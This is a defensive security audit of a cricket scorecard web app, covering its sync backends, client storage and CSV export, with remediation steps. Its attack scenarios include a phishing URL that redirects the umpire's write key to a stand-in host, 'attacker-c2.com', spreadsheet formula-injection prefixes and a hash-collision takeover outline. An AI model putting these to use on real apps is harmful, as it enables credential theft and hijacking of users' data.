# Cricket Scorecard PWA — Security Audit & Architectural Synthesis Report

**Report Location**: [`docs/reports/SECURITY_AUDIT_REPORT.md`](SECURITY_AUDIT_REPORT.md#L1)  
**Governance Authority**: [`docs/DIRECTORY_STRUCTURE.md`](../DIRECTORY_STRUCTURE.md#L1) & [`AGENTS.md`](../../AGENTS.md#L1)  
**Audit Scope**: Client Runtime, State Engine, Edge Serverless Backends, Export Engine  
**Target Codebase**: Cricket Scorecard PWA ([`APP_VERSION`](../../src/version.ts#L25) `v2026.11.002`)  
**Operating Constraints**: $0.00 Operating Cost (GitHub Pages static hosting, Cloudflare Workers KV free tier, Google Apps Script), Offline-First Service Worker operation, MCC Law 21.18 & ICC ODI rules compliance.

---

## Executive Summary

A comprehensive, adversarial and defensive code audit of the Cricket Scorecard PWA was executed across the client runtime, state machine, persistence layer, visual analytics, and zero-cost serverless backends ([`backend/cloudflare/worker.js`](../../backend/cloudflare/worker.js#L1) and [`backend/google-apps-script/Code.gs`](../../backend/google-apps-script/Code.gs#L1)).

The audit identified significant defensive strengths already present in the codebase:
- Comprehensive prototype pollution protection in [`src/rules.ts`](../../src/rules.ts#L218) (`isUnsafeObjectKey()`) and [`src/storage.ts`](../../src/storage.ts#L651) (`unminifyState()`).
- HTML entity encoding via [`escapeHtml()`](../../src/rules.ts#L225) across dynamic roster and scorecard table generation in [`src/ui.ts`](../../src/ui.ts#L558).
- Complete match immutability enforcement upon `MATCH_OVER` in [`src/reducer.ts`](../../src/reducer.ts#L21-L26).

However, the Red-Team uncovered a critical authentication vulnerability chain in the live sync subsystem: **Spectator read responses disclose `writeKeyHash` in plaintext, which is generated via an invertible 32-bit FNV-1a non-cryptographic hash seeded by `Math.random()`**. This enables instantaneous spectator-to-umpire privilege escalation. Additionally, an unvalidated `?backend=` query parameter creates an umpire credential harvesting vector.

The Independent Lead Security Reviewer harmonized all 10 recommendations, recalibrated edge rate-limiting to preserve the Cloudflare KV free-tier quota (1,000 writes/day), and structured an actionable 4-tier remediation roadmap.

---

## Section 1: Red-Team Offensive Findings (5 Recommendations)

### [CRITICAL] Finding RT-1: Broken Write-Key Authentication & Public Hash Disclosure in Spectator Reads
* **Affected Components**:
  - [`backend/cloudflare/worker.js`](../../backend/cloudflare/worker.js#L84): Spectator `GET /api/match/:id` returns unredacted `packet` containing `writeKeyHash`.
  - [`backend/google-apps-script/Code.gs`](../../backend/google-apps-script/Code.gs#L58): `doGet` returns unredacted `packet`.
  - [`src/sync.ts`](../../src/sync.ts#L30-L44): 32-bit FNV-1a hash (`hashWriteKey`) and PRNG key generation (`generateRandomString` via `Math.random()`).
* **Realistic Attack Scenario**:
  1. An umpire creates a live match (`m_123`). The worker hashes the secret write key with FNV-1a 32-bit and stores `packet.writeKeyHash` in KV.
  2. A spectator connects to the live match (`GET /api/match/m_123`). The worker transmits the JSON packet including `"writeKeyHash": "85f1c93a"`.
  3. Because FNV-1a operates on a 32-bit space ($2^{32} \approx 4.29 \times 10^9$), birthday-paradox collisions occur in $\approx 2^{16} = 65,536$ attempts. An attacker runs an in-browser WebAssembly collision search in under 2 seconds, obtains a colliding key, and sends `DELETE` or fraudulent `POST` state updates with `X-Write-Key: <colliding_key>`, hijacking the match.
* **Remediation**:
  1. Redact `writeKeyHash` from all spectator `GET` responses.
  2. Replace FNV-1a with Web Crypto API SHA-256 (`crypto.subtle.digest`).
  3. Replace `Math.random()` with `crypto.getRandomValues()`.

### [HIGH] Finding RT-2: Arbitrary Backend Storage Injection & Umpire Credential Exfiltration
* **Affected Components**:
  - [`src/sync.ts`](../../src/sync.ts#L980-L1019): `initLiveProviderFromUrlOrStorage()` saves `params.get('backend')` directly into `localStorage.setItem('custom_live_endpoint', ...)`.
* **Realistic Attack Scenario**:
  1. An attacker sends a phishing link to an umpire: `https://cricket.app/?live=m_finals&key=k_secret&backend=https://attacker-c2.com/api/`.
  2. The PWA ingests the `backend` parameter without validation and permanently poisons `localStorage`.
  3. Every subsequent ball scored by the umpire fires an HTTP `POST` to `attacker-c2.com` containing the plaintext `X-Write-Key` header and entire match state.
* **Remediation**:
  1. Deprecate setting custom endpoints via query parameters.
  2. Restrict custom endpoints to an explicit user setting with an approved compile-time allowlist regex.

### [HIGH] Finding RT-3: Denial of Service via Google Apps Script & Cloudflare KV Quota Exhaustion
* **Affected Components**:
  - [`backend/google-apps-script/Code.gs`](../../backend/google-apps-script/Code.gs#L43-L103): Uses `PropertiesService.getScriptProperties()` (500 KB total storage cap, 9 KB per property cap).
  - [`backend/cloudflare/worker.js`](../../backend/cloudflare/worker.js#L100): Unbounded `request.json()` ingestion.
* **Realistic Attack Scenario**:
  1. An attacker sends 60 POST requests to Google Apps Script with 8.5 KB garbage payloads.
  2. The 500 KB `ScriptProperties` quota is exhausted within seconds, crashing all subsequent scoring operations for all matches globally.
  3. On Cloudflare Workers, oversized JSON bodies consume memory and trigger CPU/bandwidth limits.
* **Remediation**:
  1. Enforce a strict 64 KB `Content-Length` clamp before body parsing.
  2. Migrate Google Apps Script persistence from `ScriptProperties` to Google Drive JSON files or Google Sheets rows.

### [HIGH] Finding RT-4: Client-Side Decompression Bomb in LZString Permalinks
* **Affected Components**:
  - [`src/storage.ts`](../../src/storage.ts#L230-L388): `_lzDecompress()` while-loop with unbounded dictionary growth and array allocations.
  - [`src/storage.ts`](../../src/storage.ts#L442-L448): Invoked on `?s=` query parameters.
* **Realistic Attack Scenario**:
  1. An attacker crafts a 20 KB compressed payload that expands into >150 MB of repetitive strings.
  2. When an umpire or spectator clicks the shared link, `_lzDecompress()` enters an unconstrained decompression loop, exhausting mobile browser heap memory and triggering an Out-Of-Memory (OOM) tab crash.
* **Remediation**:
  1. Enforce input query parameter length cap (max 32 KB).
  2. Cap decompressed output buffer at 128 KB and dictionary size at 4,096 entries inside `_lzDecompress()`.

### [MEDIUM] Finding RT-5: Umpire Demotion Logic Bypass & CSV Formula Injection
* **Affected Components**:
  - [`src/sync.ts`](../../src/sync.ts#L470): `checkUmpireTakeover()` condition requires truthy `packet.umpireClientId`.
  - [`src/v2/export.ts`](../../src/v2/export.ts#L142-L153): `formatBallByBallCSV()` quotes fields but does not sanitize leading formula characters.
* **Realistic Attack Scenario**:
  1. An attacker omitting `umpireClientId` bypasses client-side takeover demotion, leading to split-brain scoring.
  2. A malicious player or team name starting with `=cmd|` or `=HYPERLINK(` executes spreadsheet formulas when the user exports and opens ball-by-ball CSV reports.
* **Remediation**:
  1. Strengthen takeover detection to flag any packet with a higher sequence number regardless of `umpireClientId`.
  2. Sanitize CSV export fields by prepending a single quote (`'`) to values beginning with `=`, `+`, `-`, `@`, `\t`, or `\r`.

---

## Section 2: Cybersecurity Defensive Architecture Review (5 Recommendations)

### [CRYPTO] Recommendation CS-1: Modern Cryptographic Primitives & Constant-Time Verification
* **Target Threats**: OWASP A02:2021 (Cryptographic Failures), CWE-328 (Weak Hash), CWE-208 (Timing Attacks).
* **Affected Files**: [`src/sync.ts`](../../src/sync.ts#L17-L44), [`backend/cloudflare/worker.js`](../../backend/cloudflare/worker.js#L33-L40), [`backend/google-apps-script/Code.gs`](../../backend/google-apps-script/Code.gs#L19-L26).
* **Defensive Specification**:
  - Upgrade key generation to `crypto.getRandomValues()` (128 bits entropy).
  - Transition hashing to standard SHA-256 via Web Crypto API in client and Cloudflare Workers, and `Utilities.computeDigest` in Google Apps Script.
  - Implement constant-time string equality (`crypto.subtle.timingSafeEqual` in Workers, XOR accumulator in GAS) to eliminate timing side channels.

### [BROWSER] Recommendation CS-2: Strict Content Security Policy (CSP), SRI & Referrer Policy
* **Target Threats**: OWASP A05:2021 (Security Misconfiguration), W3C Subresource Integrity, Supply Chain Poisoning.
* **Affected Files**: [`index.html`](../../index.html#L3-L18), [`index.html`](../../index.html#L991-L993).
* **Defensive Specification**:
  - Add SHA-384 Subresource Integrity (`integrity="..."`) to Bootstrap 5 CSS/JS and SortableJS.
  - Add `<meta name="referrer" content="strict-origin-when-cross-origin">`.
  - Add static `<meta http-equiv="Content-Security-Policy">` restricting `default-src 'none'`, `connect-src 'self' https://*.workers.dev https://script.google.com`, `worker-src 'self'`, and script/style allowances matching static PWA needs.

### [EDGE] Recommendation CS-3: Serverless Payload Clamping & Edge Origin Scoping
* **Target Threats**: OWASP API4:2023 (Resource Consumption), CWE-400 (Uncontrolled Consumption).
* **Affected Files**: [`backend/cloudflare/worker.js`](../../backend/cloudflare/worker.js#L13-L18), [`backend/cloudflare/worker.js`](../../backend/cloudflare/worker.js#L91-L142).
* **Defensive Specification**:
  - Reject payloads > 64 KB with HTTP 413 prior to reading request body.
  - Scope CORS headers to authorized production origins (`aawc.github.io`, `*.khaneja.org`, local development) instead of wildcard `*`.

### [SCHEMA] Recommendation CS-4: Defensive Runtime Schema Validation on Packets & Permalinks
* **Target Threats**: OWASP A08:2021 (Data Integrity Failures), CWE-20 (Improper Input Validation).
* **Affected Files**: [`src/storage.ts`](../../src/storage.ts#L431-L472), [`src/sync.ts`](../../src/sync.ts#L845-L878).
* **Defensive Specification**:
  - Implement zero-dependency schema boundary validator `validateMinifiedPayload()` asserting valid match phases (`SETUP`, `TOSS`, `PLAYING_INNINGS`, `INNINGS_BREAK`, `MATCH_OVER`), rational bounds (overs $\le 100$, score $\le 2000$, wickets $\le 10$, balls $\le 5$), and bounded arrays before unminification.

### [CREDENTIAL] Recommendation CS-5: Secure Credential Lifecycle via URL Hash Fragments & Address Bar Scrubbing
* **Target Threats**: OWASP A07:2021 (Authentication Failures), CWE-598 (Sensitive Information in Query String).
* **Affected Files**: [`src/sync.ts`](../../src/sync.ts#L1021-L1060), [`src/ui.ts`](../../src/ui.ts#L214-L250).
* **Defensive Specification**:
  - Transition umpire resume links from query parameter (`?key=...`) to URL hash fragment (`#key=...`). Hash fragments are never sent over HTTP request headers and never leak into edge server logs.
  - Automatically scrub credentials from the browser address bar immediately upon ingestion using `window.history.replaceState()`.

---

## Section 3: Independent Critique & Architectural Synthesis

The Independent Lead Security Reviewer critically evaluated both sets of recommendations against the repository's core constraints:

1. **Free-Tier Quota Calibration (Cloudflare KV & Google Apps Script)**:
   - The defensive architect's suggestion to write failed-auth rate-limit counters into Cloudflare KV has a critical flaw: Cloudflare KV free tier provides only **1,000 writes per day**. An attacker submitting 1,000 invalid requests would completely exhaust the daily write quota solely through the rate limiter.
   - **Architectural Correction**: Reject invalid authentication in-memory or with an artificial delay (tarpitting) without writing failure counters to KV.
2. **Google Apps Script Execution Realities**:
   - Google Apps Script does not support the Web Crypto API; it must use `Utilities.computeDigest`.
   - Google Apps Script handles CORS via its own redirect wrapper and does not permit custom CORS configuration.
   - The 500 KB limit across all `ScriptProperties` means multi-tenant match storage on GAS requires migration to Google Drive files or Google Sheets rows.
3. **Backward Compatibility Preservation**:
   - The application must support dual-resolution for write keys: parse `#key=` hash fragments first, but maintain fallback for legacy `?key=` query parameters to avoid breaking existing saved match links.
   - Support both SHA-256 and legacy 8-character FNV-1a hashes during a 30-day migration window.

---

## Section 4: Prioritized Implementation Roadmap

```
  URGENCY / IMPACT
      ▲
      │  [P0] Immediate Security Fixes
      │  ├─ Strip writeKeyHash from spectator GET responses (Cloudflare & GAS)
      │  ├─ Migrate to Web Crypto SHA-256 & CSPRNG tokens
      │  ├─ Eliminate arbitrary ?backend= query parameter injection
      │  └─ Address bar scrubbing & #key= URL hash fragment support
      │
      │  [P1] High-Priority Hardening
      │  ├─ LZString decompression circuit-breaker (128KB output / 4,096 dict)
      │  ├─ 64KB Request Body Clamping in Cloudflare Worker
      │  ├─ CSV Formula Sanitization in formatBallByBallCSV
      │  └─ In-memory Cloudflare Worker write abuse protection
      │
      │  [P2] Medium-Priority Platform Controls
      │  ├─ Subresource Integrity (SRI) on CDN assets (Bootstrap, SortableJS)
      │  ├─ Strict Content Security Policy (CSP) & Referrer-Policy
      │  └─ Runtime schema validation for live packets & permalinks
      │
      │  [P3] Low-Priority Hygiene & Scalability
      │  ├─ Google Apps Script migration from ScriptProperties to Drive/Sheets
      │  └─ Umpire client demotion validation logic cleanup
      ▼
      ─────────────────────────────────────────────────────────────► IMPLEMENTATION COMPLEXITY
```

### Action Plan Matrix

| Tier | Task | Affected Files | Complexity | Security Impact |
| :--- | :--- | :--- | :--- | :--- |
| **P0** | Strip `writeKeyHash` from spectator GET responses | [`backend/cloudflare/worker.js`](../../backend/cloudflare/worker.js#L84), [`backend/google-apps-script/Code.gs`](../../backend/google-apps-script/Code.gs#L58) | Trivial (10m) | Eliminates spectator-to-umpire privilege escalation |
| **P0** | Upgrade to Web Crypto SHA-256 & CSPRNG | [`src/sync.ts`](../../src/sync.ts#L17-L44), [`backend/cloudflare/worker.js`](../../backend/cloudflare/worker.js#L33-L40), [`backend/google-apps-script/Code.gs`](../../backend/google-apps-script/Code.gs#L19-L26) | Low (1h) | Replaces 32-bit FNV-1a collision vulnerability |
| **P0** | Remove `?backend=` query parameter injection | [`src/sync.ts`](../../src/sync.ts#L980-L1019) | Low (30m) | Closes persistent umpire credential harvesting vector |
| **P0** | Transition to `#key=` hash fragments & URL scrubbing | [`src/sync.ts`](../../src/sync.ts#L1021-L1060), [`src/ui.ts`](../../src/ui.ts#L214-L250) | Low (45m) | Prevents token leakage in server logs and Referrer headers |
| **P1** | LZString decompression bomb circuit-breaker | [`src/storage.ts`](../../src/storage.ts#L230-L388) | Low (1h) | Prevents browser tab freeze and memory exhaustion |
| **P1** | 64KB Request Body Clamping on Worker | [`backend/cloudflare/worker.js`](../../backend/cloudflare/worker.js#L100) | Low (30m) | Mitigates edge memory exhaustion DoS |
| **P1** | CSV formula injection sanitization | [`src/v2/export.ts`](../../src/v2/export.ts#L138-L157) | Trivial (20m) | Prevents spreadsheet DDE formula execution |
| **P2** | Subresource Integrity (SRI) on CDN assets | [`index.html`](../../index.html#L8), [`index.html`](../../index.html#L991-L993) | Low (30m) | Hardens against third-party CDN tampering |
| **P2** | Content Security Policy & Referrer-Policy | [`index.html`](../../index.html#L3-L18) | Medium (1h) | Prevents unauthorized network egress and clickjacking |
| **P2** | Defensive Runtime Schema Validation | [`src/storage.ts`](../../src/storage.ts#L447), [`src/sync.ts`](../../src/sync.ts#L850) | Medium (1.5h) | Blocks malformed/tampered payload injection |
| **P3** | Google Apps Script persistence migration | [`backend/google-apps-script/Code.gs`](../../backend/google-apps-script/Code.gs#L43-L103) | High (4h) | Resolves 500KB total ScriptProperties storage ceiling |
| **P3** | Umpire client demotion validation cleanup | [`src/sync.ts`](../../src/sync.ts#L470) | Trivial (15m) | Resolves split-brain state desynchronization |

---

## Addendum: Push-to-Talk Voice Scoring Security Controls

Milestone 23 introduced Push-to-Talk Voice Scoring ([`src/voice_parser.ts`](../../src/voice_parser.ts#L1), [`src/voice_controller.ts`](../../src/voice_controller.ts#L1)) with defense-in-depth controls preserving spectator isolation, zero network egress from voice parsing, and DOM/prototype hardening:

1. **4-Layer Spectator Security Lockout**:
   - **Layer 1 (CSS Lockout)**: `.spectator-locked` rules hide `#voice-scoring-panel`, `#voice-ptt-btn`, and `#voice-followup-card` in [`src/style.css`](../../src/style.css#L2558-L2563).
   - **Layer 2 (Runtime DOM Enforcement)**: [`syncVoiceScoringVisibility()`](../../src/voice_controller.ts#L1016) and [`renderVoiceUI()`](../../src/voice_controller.ts#L731) apply `d-none`, `disabled`, and `aria-hidden="true"` whenever [`isSpectatorSession()`](../../src/voice_controller.ts#L143) is true.
   - **Layer 3 (Programmatic Guards)**: [`toggleVoicePushToTalk()`](../../src/voice_controller.ts#L1131), [`handleVoiceRecognitionAlternatives()`](../../src/voice_controller.ts#L1346), and [`handleVoiceFollowUpAction()`](../../src/voice_controller.ts#L1376) short-circuit and abort capture in spectator mode, reinforced by spectator checks inside recognition `onstart` ([`src/voice_controller.ts`](../../src/voice_controller.ts#L1198-L1202)) and `onresult` ([`src/voice_controller.ts`](../../src/voice_controller.ts#L1209-L1213)).
   - **Layer 4 (Immediate Demotion Abort)**: Mid-session umpire demotion listeners at [`src/ui.ts`](../../src/ui.ts#L202) and [`ensureSyncListeners()`](../../src/voice_controller.ts#L836-L845) invoke [`abortVoiceCapture()`](../../src/voice_controller.ts#L995) to terminate active recognition and clear pending prompts. Verified by `Test 118` ([`test/voice_test_cases.ts`](../../test/voice_test_cases.ts#L2729)).
2. **R4 Zero-Network-Egress & Zero-Paid-API Static Audit**:
   - All utterance parsing executes locally in [`parseVoiceUtterance()`](../../src/voice_parser.ts#L1902) with zero DOM/window references, zero external AI/speech vendors, zero API keys, and zero network primitives (`fetch`, `XMLHttpRequest`, `WebSocket`), enforced statically alongside `package.json` zero-runtime-dependency checks by `Test 119` ([`test/voice_test_cases.ts`](../../test/voice_test_cases.ts#L2895)).
3. **Transcript XSS, Prototype Pollution & Stale-State/Callback Guards**:
   - **Transcript XSS Prevention**: All speech transcripts, status badges, feedback banners, and follow-up prompts/buttons render strictly through `.textContent` assignments ([`createFollowUpButton()`](../../src/voice_controller.ts#L330), [`renderFollowUpCard()`](../../src/voice_controller.ts#L509), [`renderVoiceUI()`](../../src/voice_controller.ts#L777-L826)).
   - **Prototype-Pollution Filtering**: [`isUnsafeObjectKey()`](../../src/rules.ts#L218) blocks `__proto__`, `constructor`, `prototype`, and `Object.prototype` properties in [`matchPlayerName()`](../../src/voice_parser.ts#L685-L691) and [`extractVoiceMatchContext()`](../../src/voice_parser.ts#L605-L617), verified by `Test 116` ([`test/voice_test_cases.ts`](../../test/voice_test_cases.ts#L2040-L2046)).
   - **Stale-Callback & Stale-Follow-Up Invalidation**: Monotonic [`captureSessionId`](../../src/voice_controller.ts#L122) and [`sessionFinalConsumed`](../../src/voice_controller.ts#L123) prevent out-of-order or duplicate `SpeechRecognition` callback execution ([`src/voice_controller.ts`](../../src/voice_controller.ts#L1185-L1315)), while [`buildStateFingerprint()`](../../src/voice_parser.ts#L535) and [`followUpRenderToken`](../../src/voice_controller.ts#L131) invalidate stale follow-up prompts across [`interpretVoiceAlternatives()`](../../src/voice_parser.ts#L3338-L3340), [`syncVoiceScoringVisibility()`](../../src/voice_controller.ts#L1055), [`handleVoiceFollowUpAction()`](../../src/voice_controller.ts#L1430-L1457), and [`createFollowUpButton()`](../../src/voice_controller.ts#L328-L335).
